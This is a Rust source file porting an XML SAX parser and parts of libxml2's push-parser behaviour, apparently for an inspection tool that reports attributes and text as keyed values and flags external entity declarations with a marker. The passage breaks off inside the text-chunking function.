//! XML: reports attributes and element text under the dotted path of element
//! names. Port of ParserXML.cc, and of the parts of libxml2's push parser that
//! decide what its callbacks see.
//!
//! The original is a set of SAX callbacks on libxml2, run in recovery mode. The
//! callbacks are ported as they are. libxml2 is replaced by a tokenizer written
//! for this port rather than by an XML crate, because what the original reports
//! depends on details that only libxml2 has:
//!
//! - text reaches the callback in pieces, and each piece is trimmed before it is
//!   joined to the others. libxml2 cuts a text at entity and character
//!   references, at CR LF, at the first byte that is not ASCII, and every 300
//!   bytes after that, so `a &amp; b` is reported as `a&b`;
//! - entity declarations are reported, but never looked up: every reference to
//!   a declared entity counts as undeclared and adds nothing to the text;
//! - an attribute value keeps `&amp;` as `&#38;`;
//! - which errors end the parse, and which only mark the document as broken.
//!
//! An entity declared with a system identifier is how an XML document makes a
//! parser read a file or fetch a URL. The original reports each such declaration
//! as a fixed marker value that the signatures know; so does this port.
//!
//! Not ported: encodings other than UTF-8, UTF-16, ISO-8859-1 and Windows-1252
//! (a document that declares another one is an error, where libxml2 would go
//! on to convert it with iconv or ICU) and namespace diagnostics. Input that is
//! not well formed is an error here as in the original, but what is reported
//! up to and after the first error can differ: libxml2 stops at a CDATA
//! section that follows certain errors, and reads on differently after a
//! broken XML declaration.

use super::json::KeyStack;
use crate::parser::{Buffered, Parser, Receiver, F_BOTH};
use std::collections::{HashMap, HashSet};

/// At least four bytes are needed to recognise the encoding; five when the
/// document starts with a declaration.
const FIRST_BUFFER_SIZE: usize = 5;
/// libxml2 hands text on in pieces of this size.
const BIG_BUFFER_SIZE: usize = 300;
/// Reported for every entity that is declared with a system identifier.
const EXTERNAL_ENTITY_MARKER: &[u8] = b"08a80340-06d3-11ea-9f87-0242ac11000f";

/// What the bytes 0x80 to 0x9f stand for in Windows-1252; the rest of it is
/// ISO-8859-1. The five bytes it leaves undefined stand for themselves.
const WINDOWS_1252_HIGH: [u16; 32] = [
    0x20ac, 0x81, 0x201a, 0x192, 0x201e, 0x2026, 0x2020, 0x2021, 0x2c6, 0x2030, 0x160, 0x2039, 0x152, 0x8d, 0x17d, 0x8f, 0x90, 0x2018, 0x2019, 0x201c, 0x201d,
    0x2022, 0x2013, 0x2014, 0x2dc, 0x2122, 0x161, 0x203a, 0x153, 0x9d, 0x17e, 0x178,
];

/// Whether an encoding, named without punctuation and in lower case, writes
/// ASCII characters as something other than their ASCII bytes.
pub(crate) fn hides_ascii(name: &[u8]) -> bool {
    let is = |prefix: &[u8]| name.starts_with(prefix);
    // IBM code pages are EBCDIC, except the two that are ASCII and Latin-1
    let ibm = (is(b"ibm") || is(b"cp0") || is(b"ebcdic")) && !matches!(name, b"ibm367" | b"ibm819");
    is(b"utf7") || is(b"unicode11utf7") || is(b"utf32") || is(b"ucs4") || is(b"ucs2") || is(b"utf16") || ibm
}

fn is_space(c: u8) -> bool {
    matches!(c, b' ' | b'\t' | b'\n' | 0x0b | 0x0c | b'\r')
}

fn trim(text: &[u8]) -> &[u8] {
    let start = text.iter().position(|&c| !is_space(c)).unwrap_or(text.len());
    let end = text.iter().rposition(|&c| !is_space(c)).map_or(start, |last| last + 1);
    &text[start..end]
}

/// What is known about an element that is still open.
#[derive(Default)]
struct ElemTrackInfo {
    value: Vec<u8>,
    has_children: bool,
}

/// The SAX callbacks of the original and the state they share.
struct Handlers {
    receiver: Buffered,
    key: KeyStack,
    elem_track_stack: Vec<ElemTrackInfo>,
    /// A callback found something that ends the parse.
    failed: bool,
    parser_depth: usize,
}

impl Handlers {
    fn on_start_element(&mut self, localname: &[u8], attributes: &[Attribute], receiver: &mut dyn Receiver) {
        // a script element has no place in a data document
        if localname.eq_ignore_ascii_case(b"script") {
            self.failed = true;
        }
        self.key.push(localname);
        for attribute in attributes {
            self.key.push(&attribute.localname);
            if self.receiver.on_kv(self.key.as_bytes(), &attribute.value, F_BOTH, self.parser_depth, receiver) != 0 {
                self.failed = true;
            }
            self.key.pop();
        }
        if let Some(parent) = self.elem_track_stack.last_mut() {
            parent.has_children = true;
        }
        self.elem_track_stack.push(ElemTrackInfo::default());
    }

    fn on_end_element(&mut self, receiver: &mut dyn Receiver) {
        let Some(elem) = self.elem_track_stack.pop() else { return };
        // An element that only wraps other elements is not reported. One with
        // text, or with nothing in it at all, is.
        let is_wrapper = elem.has_children && elem.value.is_empty();
        if !is_wrapper {
            if self.receiver.on_key(self.key.as_bytes()) != 0 {
                self.failed = true;
            }
            if self.receiver.on_value(&elem.value, receiver) != 0 {
                self.failed = true;
            }
            if self.receiver.on_kv_done(receiver) != 0 {
                self.failed = true;
            }
        }
        self.key.pop();
    }

    /// Each piece of text is trimmed on its own before it is added to the value
    /// of the element, so that line breaks around tags do not end up in it.
    fn on_characters(&mut self, text: &[u8]) {
        if let Some(elem) = self.elem_track_stack.last_mut() {
            elem.value.extend_from_slice(trim(text));
        }
    }

    /// An entity that is read from somewhere else was declared.
    fn on_external_entity(&mut self, receiver: &mut dyn Receiver) {
        if self.receiver.on_key(self.key.as_bytes()) != 0 {
            self.failed = true;
        }
        if self.receiver.on_value(EXTERNAL_ENTITY_MARKER, receiver) != 0 {
            self.failed = true;
        }
        if self.receiver.on_kv_done(receiver) != 0 {
            self.failed = true;
        }
    }
}

struct Attribute {
    prefix: Option<Vec<u8>>,
    localname: Vec<u8>,
    value: Vec<u8>,
}

/// The name of a declared attribute and its default value.
type AttributeDefault = (Vec<u8>, Vec<u8>);

/// An attribute as it is read from a start tag: prefix, local name, value.
type ParsedAttribute = (Option<Vec<u8>>, Vec<u8>, Vec<u8>);

/// Where libxml2's push parser is in the document.
#[derive(Clone, Copy, PartialEq)]
enum InState {
    Start,
    /// Before the document type declaration.
    Misc,
    /// After it, before the root element.
    Prolog,
    /// Inside the internal subset of the document type declaration.
    Dtd,
    StartTag,
    Content,
    CdataSection,
    EndTag,
    /// After the root element.
    Epilog,
    Eof,
}

/// What libxml2 last waited for. While it waits for the end of one of these,
/// or of a tag, it does not look at new input that has no `>` in it.
#[derive(Clone, Copy, PartialEq)]
enum Waiting {
    Nothing,
    Pi,
    Comment,
    Doctype,
}

#[derive(Clone, Copy, PartialEq)]
enum Encoding {
    Utf8,
    Latin1,
    Windows1252,
    Utf16Le,
    Utf16Be,
}

fn is_blank(c: u8) -> bool {
    matches!(c, b' ' | b'\t' | b'\n' | b'\r')
}

/// A character that XML allows in a document.
fn is_char(c: u32) -> bool {
    matches!(c, 0x9 | 0xa | 0xd | 0x20..=0xd7ff | 0xe000..=0xfffd | 0x10000..=0x10ffff)
}

/// For bytes; a character above ASCII is judged by `is_wide_name_start`,
/// except in the value of an entity, where any is taken.
fn is_name_start(c: u8, colon: bool) -> bool {
    c.is_ascii_alphabetic() || c == b'_' || c >= 0x80 || (colon && c == b':')
}

fn is_name_char(c: u8, colon: bool) -> bool {
    is_name_start(c, colon) || c.is_ascii_digit() || c == b'-' || c == b'.'
}

/// A character above ASCII that a name may start with.
fn is_wide_name_start(c: u32) -> bool {
    matches!(c, 0xc0..=0xd6 | 0xd8..=0xf6 | 0xf8..=0x2ff | 0x370..=0x37d | 0x37f..=0x1fff | 0x200c..=0x200d | 0x2070..=0x218f | 0x2c00..=0x2fef | 0x3001..=0xd7ff | 0xf900..=0xfdcf | 0xfdf0..=0xfffd | 0x10000..=0xeffff)
}

/// A character above ASCII that a name may go on with.
fn is_wide_name_char(c: u32) -> bool {
    is_wide_name_start(c) || matches!(c, 0xb7 | 0x300..=0x36f | 0x203f..=0x2040)
}

fn is_pubid_char(c: u8) -> bool {
    c.is_ascii_alphanumeric() || b" \r\n-'()+,./:=?;!*#@$_%".contains(&c)
}

fn push_utf8(out: &mut Vec<u8>, code: u32) {
    match char::from_u32(code) {
        Some(c) => out.extend_from_slice(c.encode_utf8(&mut [0; 4]).as_bytes()),
        // a lone surrogate, written the way UTF-8 would if it were allowed
        None => out.extend_from_slice(&[(code >> 12) as u8 | 0xe0, ((code >> 6) & 0x3f) as u8 | 0x80, (code & 0x3f) as u8 | 0x80]),
    }
}

fn find(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack.windows(needle.len()).position(|window| window == needle)
}

fn join_qname(prefix: &Option<Vec<u8>>, localname: &[u8]) -> Vec<u8> {
    let mut name = Vec::new();
    if let Some(prefix) = prefix {
        name.extend_from_slice(prefix);
        name.push(b':');
    }
    name.extend_from_slice(localname);
    name
}

/// A URI reference read the way libxml2 reads one, which is by the letter of
/// RFC 3986: no blanks, no backslashes, no bytes above ASCII, no `%` that is
/// not followed by two hex digits.
struct Uri<'a> {
    text: &'a [u8],
    at: usize,
}

/// What matters of a valid URI reference.
struct UriParts {
    has_scheme: bool,
    has_fragment: bool,
}

impl Uri<'_> {
    fn peek(&self, ahead: usize) -> u8 {
        self.text.get(self.at + ahead).copied().unwrap_or(0)
    }

    fn is_unreserved(&self) -> bool {
        self.peek(0).is_ascii_alphanumeric() || matches!(self.peek(0), b'-' | b'.' | b'_' | b'~')
    }

    fn is_pct_encoded(&self) -> bool {
        self.peek(0) == b'%' && self.peek(1).is_ascii_hexdigit() && self.peek(2).is_ascii_hexdigit()
    }

    fn is_sub_delim(&self) -> bool {
        matches!(self.peek(0), b'!' | b'$' | b'&' | b'(' | b')' | b'*' | b'+' | b',' | b';' | b'=' | b'\'')
    }

    fn is_pchar(&self) -> bool {
        self.is_unreserved() || self.is_pct_encoded() || self.is_sub_delim() || matches!(self.peek(0), b':' | b'@')
    }

    fn step(&mut self) {
        self.at += if self.peek(0) == b'%' { 3 } else { 1 };
    }

    fn scheme(&mut self) -> bool {
        if !self.peek(0).is_ascii_alphabetic() {
            return false;
        }
        while self.peek(0).is_ascii_alphanumeric() || matches!(self.peek(0), b'+' | b'-' | b'.') {
            self.at += 1;
        }
        true
    }

    /// `user@host:port`, each part optional except that a colon needs a port.
    fn authority(&mut self) -> bool {
        let start = self.at;
        while self.is_unreserved() || self.is_pct_encoded() || self.is_sub_delim() || self.peek(0) == b':' {
            self.step();
        }
        if self.peek(0) == b'@' {
            self.at += 1;
        } else {
            self.at = start;
        }
        if self.peek(0) == b'[' {
            while self.peek(0) != b']' && self.peek(0) != 0 {
                self.at += 1;
            }
            if self.peek(0) != b']' {
                return false;
            }
            self.at += 1;
        } else {
            while self.is_unreserved() || self.is_pct_encoded() || self.is_sub_delim() {
                self.step();
            }
        }
        if self.peek(0) == b':' {
            self.at += 1;
            let digits = self.at;
            let mut port: u32 = 0;
            while self.peek(0).is_ascii_digit() {
                port = match port.checked_mul(10).and_then(|port| port.checked_add(u32::from(self.peek(0) - b'0'))) {
                    Some(port) if port <= i32::MAX as u32 => port,
                    _ => return false,
                };
                self.at += 1;
            }
            if self.at == digits {
                return false;
            }
        }
        true
    }

    fn segment(&mut self, forbid: u8, may_be_empty: bool) -> bool {
        if !self.is_pchar() {
            return may_be_empty;
        }
        while self.is_pchar() && self.peek(0) != forbid {
            self.step();
        }
        true
    }

    fn more_segments(&mut self) {
        while self.peek(0) == b'/' {
            self.at += 1;
            self.segment(0, true);
        }
    }

    /// What follows the scheme, or stands in its place. In a reference without
    /// a scheme the first segment may not hold a colon.
    fn path(&mut self, first_forbid: u8) -> bool {
        if self.peek(0) == b'/' && self.peek(1) == b'/' {
            self.at += 2;
            if !self.authority() {
                return false;
            }
            self.more_segments();
        } else if self.peek(0) == b'/' {
            self.at += 1;
            if self.segment(0, false) {
                self.more_segments();
            }
        } else if self.is_pchar() {
            if !self.segment(first_forbid, false) {
                return false;
            }
            self.more_segments();
        }
        true
    }

    /// The query and the fragment; nothing may follow them.
    fn tail(&mut self) -> Option<bool> {
        if self.peek(0) == b'?' {
            self.at += 1;
            while self.is_pchar() || matches!(self.peek(0), b'/' | b'?') {
                self.step();
            }
        }
        let has_fragment = self.peek(0) == b'#';
        if has_fragment {
            self.at += 1;
            while self.is_pchar() || matches!(self.peek(0), b'/' | b'?' | b'[' | b']') {
                self.step();
            }
        }
        (self.at >= self.text.len()).then_some(has_fragment)
    }

    /// First as a URI with a scheme, then as a relative reference.
    fn parse(text: &[u8]) -> Option<UriParts> {
        let mut uri = Uri { text, at: 0 };
        if uri.scheme() && uri.peek(0) == b':' {
            uri.at += 1;
            if uri.path(0) {
                if let Some(has_fragment) = uri.tail() {
                    return Some(UriParts { has_scheme: true, has_fragment });
                }
            }
        }
        let mut uri = Uri { text, at: 0 };
        if !uri.path(b':') {
            return None;
        }
        uri.tail().map(|has_fragment| UriParts { has_scheme: false, has_fragment })
    }
}

/// The stand-in for libxml2's push parser: takes the document in pieces and
/// calls the handlers for what it finds.
struct Sax {
    /// Bytes that arrived and were not read yet, as UTF-8.
    input: Vec<u8>,
    cur: usize,
    instate: InState,
    waiting: Waiting,
    encoding: Encoding,
    /// Bytes of a UTF-16 unit or pair that is not complete yet.
    undecoded: Vec<u8>,
    /// The names of the open elements, as written.
    names: Vec<Vec<u8>>,
    /// The namespace prefixes that are declared at this point, and how many of
    /// them each open element declared.
    prefixes: Vec<Vec<u8>>,
    prefix_counts: Vec<usize>,
    /// How far into the unread input the end of the internal subset was
    /// already searched for.
    check_index: usize,
    well_formed: bool,
    /// Whether the last problem found is one of the two the original overlooks:
    /// a second XML declaration, or a reference to an entity that is not declared.
    last_error_ignorable: Option<bool>,
    standalone: bool,
    has_external_subset: bool,
    has_pe_refs: bool,
    /// Text is read as single bytes after it turned out not to be UTF-8.
    bytes_only: bool,
    /// Default values of attributes: element name to (attribute name, value).
    defaults: HashMap<Vec<u8>, Vec<AttributeDefault>>,
    /// Declared attributes, as (element, attribute), and whether their type
    /// makes their values lose surplus blanks.
    declared: HashMap<(Vec<u8>, Vec<u8>), bool>,
    normalized: HashSet<(Vec<u8>, Vec<u8>)>,
}

impl Sax {
    /// `first` holds the first bytes of the document, at least four of them.
    fn new(first: &[u8]) -> Self {
        let mut sax = Self {
            input: Vec::new(),
            cur: 0,
            instate: InState::Start,
            waiting: Waiting::Nothing,
            encoding: Encoding::Utf8,
            undecoded: Vec::new(),
            names: Vec::new(),
            prefixes: Vec::new(),
            prefix_counts: Vec::new(),
            check_index: 0,
            well_formed: true,
            last_error_ignorable: None,
            standalone: false,
            has_external_subset: false,
            has_pe_refs: false,
            bytes_only: false,
            defaults: HashMap::new(),
            declared: HashMap::new(),
            normalized: HashSet::new(),
        };
        let mut skip = 0;
        match first {
            [0xff, 0xfe, ..] => (sax.encoding, skip) = (Encoding::Utf16Le, 2),
            [0xfe, 0xff, ..] => (sax.encoding, skip) = (Encoding::Utf16Be, 2),
            [0xef, 0xbb, 0xbf, ..] => skip = 3,
            [b'<', 0, b'?', 0, ..] => sax.encoding = Encoding::Utf16Le,
            [0, b'<', 0, b'?', ..] => sax.encoding = Encoding::Utf16Be,
            _ => {}
        }
        sax.append(&first[skip..]);
        sax
    }

    /// Adds input, converting it to UTF-8.
    fn append(&mut self, data: &[u8]) {
        match self.encoding {
            Encoding::Utf8 => self.input.extend_from_slice(data),
            Encoding::Latin1 => {
                for &c in data {
                    push_utf8(&mut self.input, u32::from(c));
                }
            }
            Encoding::Windows1252 => {
                for &c in data {
                    let code = if (0x80..0xa0).contains(&c) { u32::from(WINDOWS_1252_HIGH[usize::from(c) - 0x80]) } else { u32::from(c) };
                    push_utf8(&mut self.input, code);
                }
            }
            Encoding::Utf16Le | Encoding::Utf16Be => {
                self.undecoded.extend_from_slice(data);
                let little = self.encoding == Encoding::Utf16Le;
                let unit = |pair: &[u8]| if little { u16::from_le_bytes([pair[0], pair[1]]) } else { u16::from_be_bytes([pair[0], pair[1]]) };
                let mut at = 0;
                while at + 2 <= self.undecoded.len() {
                    let first = unit(&self.undecoded[at..]);
                    let code = if (0xd800..0xdc00).contains(&first) {
                        if at + 4 > self.undecoded.len() {
                            break;
                        }
                        let second = unit(&self.undecoded[at + 2..]);
                        at += 2;
                        0x10000 + ((u32::from(first) & 0x3ff) << 10) + (u32::from(second) & 0x3ff)
                    } else {
                        u32::from(first)
                    };
                    at += 2;
                    push_utf8(&mut self.input, code);
                }
                self.undecoded.drain(..at);
            }
        }
    }

    fn at(&self, index: usize) -> u8 {
        self.input.get(index).copied().unwrap_or(0)
    }

    /// The byte that is read next; zero at the end of what arrived.
    fn raw(&self) -> u8 {
        self.at(self.cur)
    }

    fn nxt(&self, ahead: usize) -> u8 {
        self.at(self.cur + ahead)
    }

    fn rest(&self) -> &[u8] {
        &self.input[self.cur.min(self.input.len())..]
    }

    fn avail(&self) -> usize {
        self.input.len().saturating_sub(self.cur)
    }

    fn starts_with(&self, text: &[u8]) -> bool {
        self.rest().starts_with(text)
    }

    /// The document is not well formed.
    fn fatal(&mut self) {
        self.well_formed = false;
        self.last_error_ignorable = Some(false);
    }

    /// Not well formed either, but in a way the original lets pass.
    fn fatal_ignorable(&mut self) {
        self.well_formed = false;
        self.last_error_ignorable = Some(true);
    }

    /// A problem that leaves the document well formed, but replaces the last
    /// problem that was found.
    fn error(&mut self) {
        self.last_error_ignorable = Some(false);
    }

    /// Nothing more is read.
    fn halt(&mut self) {
        self.instate = InState::Eof;
        self.input.clear();
        self.cur = 0;
    }

    fn skip_blanks(&mut self) -> usize {
        let start = self.cur;
        while is_blank(self.raw()) && self.cur < self.input.len() {
            self.cur += 1;
        }
        self.cur - start
    }

    /// A name, with or without colons in it.
    fn parse_name(&mut self, colon: bool) -> Option<Vec<u8>> {
        let start = self.cur;
        self.cur += self.name_char_len(true, colon);
        if self.cur == start {
            return None;
        }
        self.skip_name_chars(colon);
        Some(self.input[start..self.cur].to_vec())
    }

    fn skip_name_chars(&mut self, colon: bool) {
        loop {
            let len = self.name_char_len(false, colon);
            if len == 0 {
                break;
            }
            self.cur += len;
        }
    }

    /// How many bytes the character at the read position takes, if a name can
    /// start with it (`first`) or go on with it; zero otherwise. A byte that is
    /// not UTF-8 is found here, as a side effect.
    fn name_char_len(&mut self, first: bool, colon: bool) -> usize {
        if self.cur >= self.input.len() {
            return 0;
        }
        let c = self.raw();
        if c < 0x80 {
            return usize::from(if first { is_name_start(c, colon) } else { is_name_char(c, colon) });
        }
        let (code, len) = self.current_char();
        if if first { is_wide_name_start(code) } else { is_wide_name_char(code) } {
            len
        } else {
            0
        }
    }

    /// A name with an optional prefix. Only the first colon separates a prefix.
    fn parse_qname(&mut self) -> Option<(Option<Vec<u8>>, Vec<u8>)> {
        let Some(first) = self.parse_name(false) else {
            // a name that starts with a colon has no prefix
            if self.raw() != b':' {
                return None;
            }
            let name = self.parse_name(true)?;
            self.error();
            return Some((None, name));
        };
        if self.raw() != b':' {
            return Some((None, first));
        }
        self.cur += 1;
        let Some(mut second) = self.parse_name(false) else {
            // not a name after the colon: everything is the local name
            self.error();
            let mut name = first;
            name.push(b':');
            let rest = self.cur;
            self.skip_name_chars(true);
            name.extend_from_slice(&self.input[rest..self.cur]);
            return Some((None, name));
        };
        if self.raw() == b':' {
            self.error();
            self.cur += 1;
            second.push(b':');
            second.extend(self.parse_name(true).unwrap_or_default());
        }
        Some((Some(first), second))
    }

    /// The character at the read position and its length in bytes. A line end
    /// is always a line feed. Zero stands for the end of the input.
    fn current_char(&mut self) -> (u32, usize) {
        let c = self.raw();
        if self.cur >= self.input.len() {
            return (0, 0);
        }
        if c == b'\r' {
            if self.nxt(1) == b'\n' {
                self.cur += 1;
            }
            return (0xa, 1);
        }
        if c < 0x80 || self.bytes_only {
            if c == 0 {
                self.fatal();
            }
            return (u32::from(c), 1);
        }
        let len = match c {
            0xc1..=0xdf => 2,
            0xe0..=0xef => 3,
            0xf0..=0xf7 => 4,
            _ => 0,
        };
        let continues = |index: usize| self.at(self.cur + index) & 0xc0 == 0x80;
        if len == 0 || !(1..len).all(continues) {
            // a character cut off by the end of the input is not judged yet
            if self.avail() < 4 {
                return (0, 0);
            }
            self.fatal();
            self.bytes_only = true;
            return (u32::from(c), 1);
        }
        let mut code = u32::from(c) & (0xff >> (len + 1));
        for index in 1..len {
            code = (code << 6) | (u32::from(self.at(self.cur + index)) & 0x3f);
        }
        if !is_char(code) {
            self.fatal();
        }
        (code, len)
    }

    /// `&#N;` or `&#xN;`. Zero when it does not name a character.
    fn parse_char_ref(&mut self) -> u32 {
        let mut val: u32 = 0;
        let mut count = 0;
        let hex = self.nxt(2) == b'x';
        self.cur += if hex { 3 } else { 2 };
        while self.raw() != b';' {
            // the counter is the original's guard against endless digits; it
            // also makes hex letters invalid after the tenth digit
            if count > 20 {
                count = 0;
            } else {
                count += 1;
            }
            let c = self.raw();
            let digit = match c {
                b'0'..=b'9' => u32::from(c - b'0'),
                b'a'..=b'f' if hex && count < 20 => u32::from(c - b'a') + 10,
                b'A'..=b'F' if hex && count < 20 => u32::from(c - b'A') + 10,
                _ => {
                    self.fatal();
                    val = 0;
                    break;
                }
            };
            val = (val * if hex { 16 } else { 10 } + digit).min(0x110000);
            self.cur += 1;
            count += 1;
        }
        if self.raw() == b';' {
            self.cur += 1;
        }
        if val < 0x110000 && is_char(val) {
            return val;
        }
        self.fatal();
        0
    }

    /// `&name;`. Only the five predefined entities stand for something; every
    /// other one counts as undeclared, since the original gives libxml2 no way
    /// to look up the entities that the document declares.
    fn parse_entity_ref(&mut self) -> Option<u8> {
        self.cur += 1;
        let Some(name) = self.parse_name(true) else {
            self.fatal();
            return None;
        };
        if self.raw() != b';' {
            self.fatal();
            return None;
        }
        self.cur += 1;
        match name.as_slice() {
            b"lt" => return Some(b'<'),
            b"gt" => return Some(b'>'),
            b"amp" => return Some(b'&'),
            b"apos" => return Some(b'\''),
            b"quot" => return Some(b'"'),
            _ => {}
        }
        if self.standalone || (!self.has_external_subset && !self.has_pe_refs) {
            self.fatal_ignorable();
        } else {
            // the entity may be declared where this parser does not look
            self.error();
        }
        None
    }

    /// A quoted attribute value, with references resolved and every blank
    /// turned into a space. `None` if there is no quote to start it.
    fn parse_att_value(&mut self, normalize: bool) -> Option<Vec<u8>> {
        let limit = self.raw();
        if limit != b'"' && limit != b'\'' {
            self.fatal();
            return None;
        }
        self.cur += 1;
        let mut buf = Vec::new();
        let mut in_space = false;
        loop {
            let (c, len) = self.current_char();
            if self.raw() == limit || !is_char(c) || c == u32::from(b'<') {
                break;
            }
            if c == u32::from(b'&') {
                in_space = false;
                if self.nxt(1) == b'#' {
                    match self.parse_char_ref() {
                        // an ampersand stays a reference, as libxml2 leaves it
                        // when it is not asked to substitute entities
                        0x26 => buf.extend_from_slice(b"&#38;"),
                        0 => {}
                        val => push_utf8(&mut buf, val),
                    }
                } else {
                    match self.parse_entity_ref() {
                        Some(b'&') => buf.extend_from_slice(b"&#38;"),
                        Some(c) => buf.push(c),
                        None => {}
                    }
                }
                continue;
            }
            if matches!(c, 0x20 | 0xd | 0xa | 0x9) {
                if !buf.is_empty() || !normalize {
                    if !normalize || !in_space {
                        buf.push(b' ');
                    }
                    in_space = true;
                }
            } else {
                in_space = false;
                buf.extend_from_slice(&self.input[self.cur..self.cur + len]);
            }
            self.cur += len;
        }
        if in_space && normalize {
            while buf.last() == Some(&b' ') {
                buf.pop();
            }
        }
        if self.raw() == limit && self.cur < self.input.len() {
            self.cur += 1;
        } else {
            // a `<`, a character that is not allowed, or the end of the input
            self.fatal();
        }
        Some(buf)
    }

    /// Reads a start tag up to, but not including, its `>` or `/>`, and reports
    /// the element. Returns the name as written, or `None` if there is none.
    fn parse_start_tag(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) -> Option<Vec<u8>> {
        self.cur += 1;
        let Some((prefix, localname)) = self.parse_qname() else {
            self.fatal();
            return None;
        };
        let qname = join_qname(&prefix, &localname);
        let mut attributes: Vec<Attribute> = Vec::new();
        // the prefixes this tag declares; an empty one stands for the default namespace
        let mut declared: Vec<Vec<u8>> = Vec::new();
        self.skip_blanks();
        loop {
            let c = self.raw();
            if c == b'>' || (c == b'/' && self.nxt(1) == b'>') || !is_char(u32::from(c)) || self.cur >= self.input.len() {
                break;
            }
            if let Some((prefix, localname, value)) = self.parse_attribute(&qname) {
                // namespace declarations are not attributes
                if prefix.is_none() && localname == b"xmlns" {
                    self.declare_namespace(Vec::new(), &value, &mut declared);
                } else if prefix.as_deref() == Some(b"xmlns") {
                    self.declare_namespace(localname, &value, &mut declared);
                } else {
                    if attributes.iter().any(|a| a.prefix == prefix && a.localname == localname) {
                        // reported all the same
                        self.fatal();
                    }
                    attributes.push(Attribute { prefix, localname, value });
                }
            }
            let c = self.raw();
            if c == b'>' || (c == b'/' && self.nxt(1) == b'>') {
                break;
            }
            if self.skip_blanks() == 0 {
                self.fatal();
                break;
            }
        }
        if let Some(defaults) = self.defaults.get(&qname) {
            for (name, value) in defaults {
                let (prefix, localname) = match name.iter().position(|&c| c == b':') {
                    Some(colon) if colon > 0 => (Some(name[..colon].to_vec()), name[colon + 1..].to_vec()),
                    _ => (None, name.clone()),
                };
                if prefix.as_deref() == Some(b"xmlns") {
                    if !declared.contains(&localname) {
                        declared.push(localname);
                    }
                } else if (prefix.is_some() || localname != b"xmlns") && !attributes.iter().any(|a| a.prefix == prefix && a.localname == localname) {
                    attributes.push(Attribute { prefix, localname, value: value.clone() });
                }
            }
        }
        self.prefix_counts.push(declared.len());
        self.prefixes.append(&mut declared);
        // A prefix that no element in scope declares is noted, though it does
        // not make the document count as broken by itself.
        let undeclared = |sax: &Self, prefix: &Option<Vec<u8>>| prefix.as_ref().is_some_and(|prefix| prefix != b"xml" && !sax.prefixes.contains(prefix));
        if attributes.iter().any(|a| undeclared(self, &a.prefix)) || undeclared(self, &prefix) {
            self.error();
        }
        handlers.on_start_element(&localname, &attributes, receiver);
        Some(qname)
    }

    /// `xmlns="uri"` (with an empty `prefix`) or `xmlns:prefix="uri"` in a start tag.
    fn declare_namespace(&mut self, prefix: Vec<u8>, uri: &[u8], declared: &mut Vec<Vec<u8>>) {
        const XML_NAMESPACE: &[u8] = b"http://www.w3.org/XML/1998/namespace";
        const XMLNS_NAMESPACE: &[u8] = b"http://www.w3.org/2000/xmlns/";
        if prefix.is_empty() {
            if uri.is_empty() {
                // takes the default namespace away again
            } else if uri == XML_NAMESPACE || uri == XMLNS_NAMESPACE {
                return self.error();
            } else if !Uri::parse(uri).is_some_and(|parts| parts.has_scheme) {
                // no URI, or a relative one, which only draws a warning; both
                // replace the last problem found
                self.error();
            }
        } else if prefix == b"xml" || prefix == b"xmlns" || uri.is_empty() || uri == XML_NAMESPACE || uri == XMLNS_NAMESPACE {
            // none of these may be declared; binding `xml` to its own namespace is let pass
            if !(prefix == b"xml" && uri == XML_NAMESPACE) {
                self.error();
            }
            return;
        } else if Uri::parse(uri).is_none() {
            self.error();
        }
        if declared.contains(&prefix) {
            self.fatal();
        } else {
            declared.push(prefix);
        }
    }

    /// The element that was opened last is closed: its namespace declarations end.
    fn pop_namespaces(&mut self) {
        let count = self.prefix_counts.pop().unwrap_or(0);
        self.prefixes.truncate(self.prefixes.len().saturating_sub(count));
    }

    /// `name = "value"`. `None` when there is no name, no `=` or no quoted value.
    fn parse_attribute(&mut self, element: &[u8]) -> Option<ParsedAttribute> {
        let Some((prefix, localname)) = self.parse_qname() else {
            self.fatal();
            return None;
        };
        let normalize = !self.normalized.is_empty() && self.normalized.contains(&(element.to_vec(), join_qname(&prefix, &localname)));
        self.skip_blanks();
        if self.raw() != b'=' {
            self.fatal();
            return None;
        }
        self.cur += 1;
        self.skip_blanks();
        let value = self.parse_att_value(normalize)?;
        Some((prefix, localname, value))
    }

    /// An end tag closes the innermost open element, whatever name it carries.
    fn parse_end_tag(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        self.cur += 2;
        let expected = self.names.last().cloned().unwrap_or_default();
        let after = self.at(self.cur + expected.len());
        if self.starts_with(&expected) && (after == b'>' || is_blank(after)) {
            self.cur += expected.len();
        } else {
            // the right name followed by something else is still the right name
            if self.parse_name(true).as_deref() != Some(expected.as_slice()) {
                self.fatal();
            }
        }
        self.skip_blanks();
        if self.raw() == b'>' {
            self.cur += 1;
        } else {
            self.fatal();
        }
        handlers.on_end_element(receiver);
    }

    /// `&...;` in text.
    fn parse_reference(&mut self, handlers: &mut Handlers) {
        if self.nxt(1) == b'#' {
            let val = self.parse_char_ref();
            if val != 0 {
                let mut out = Vec::new();
                push_utf8(&mut out, val);
                handlers.on_characters(&out);
            }
            return;
        }
        let Some(c) = self.parse_entity_ref() else { return };
        // once the document is broken, libxml2 no longer hands on what the
        // predefined entities stand for
        if self.well_formed {
            handlers.on_characters(&[c]);
        }
    }

    /// Text, as far as it can be read in one go: up to a `<`, a `&`, or the end
    /// of what arrived. Reproduces where libxml2 cuts text into pieces.
    fn parse_char_data(&mut self, handlers: &mut Handlers) {
        // bytes that the quick scan runs over
        let plain = |c: u8| c == 0x9 || ((0x20..=0x7f).contains(&c) && !matches!(c, b'&' | b'<' | b']'));
        let ascii_text = |c: u8| (0x20..=0x7f).contains(&c) || c == 0x9 || c == 0xa;
        let mut at = self.cur;
        loop {
            loop {
                while self.at(at) == b' ' {
                    at += 1;
                }
                if self.at(at) != b'\n' {
                    break;
                }
                at += 1;
            }
            if self.at(at) == b'<' {
                // only blanks before the tag: nothing to report
                self.cur = at;
                return;
            }
            loop {
                while plain(self.at(at)) {
                    at += 1;
                }
                match self.at(at) {
                    b'\n' => at += 1,
                    b']' => {
                        if self.at(at + 1) == b']' && self.at(at + 2) == b'>' {
                            // the end of a CDATA section where none was open;
                            // the text before it is dropped
                            self.fatal();
                            self.cur = at + 1;
                            return;
                        }
                        at += 1;
                    }
                    _ => break,
                }
            }
            if at > self.cur {
                handlers.on_characters(&self.input[self.cur..at]);
            }
            self.cur = at;
            if self.at(at) == b'\r' && self.at(at + 1) == b'\n' {
                // the CR is left out and the text goes on with the LF, as a new piece
                self.cur = at + 1;
                at += 2;
                if ascii_text(self.at(at)) {
                    continue;
                }
                break;
